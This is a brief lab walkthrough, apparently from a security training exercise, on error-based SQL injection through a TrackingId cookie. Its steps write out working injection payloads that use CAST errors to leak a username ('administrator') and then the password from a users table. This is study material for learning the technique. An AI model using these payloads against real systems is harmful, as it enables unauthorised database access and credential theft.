## Lab 12: Visible error-based SQL injection
Exaploit vulnerability where database prints errors in the UI.

### Steps
1) `TrackingId=ogAZZfxtOKUELbuJ' AND CAST((SELECT 1) AS int)--` errors saying that `AND` condition must be boolean.
2) `TrackingId=ogAZZfxtOKUELbuJ' AND 1=CAST((SELECT 1) AS int)--` succeeds.
3) `TrackingId=ogAZZfxtOKUELbuJ' AND 1=CAST((SELECT username FROM users) AS int)--` errors saying a truncated message about the error.
4) `TrackingId=' AND 1=CAST((SELECT username FROM users) AS int)--` to give extra space to see the error message.
5) Adapt query to leak more useful data:
```sql
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```
```
> ERROR: invalid input syntax for type integer: "administrator"
```
6) Leak password:
```sql
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```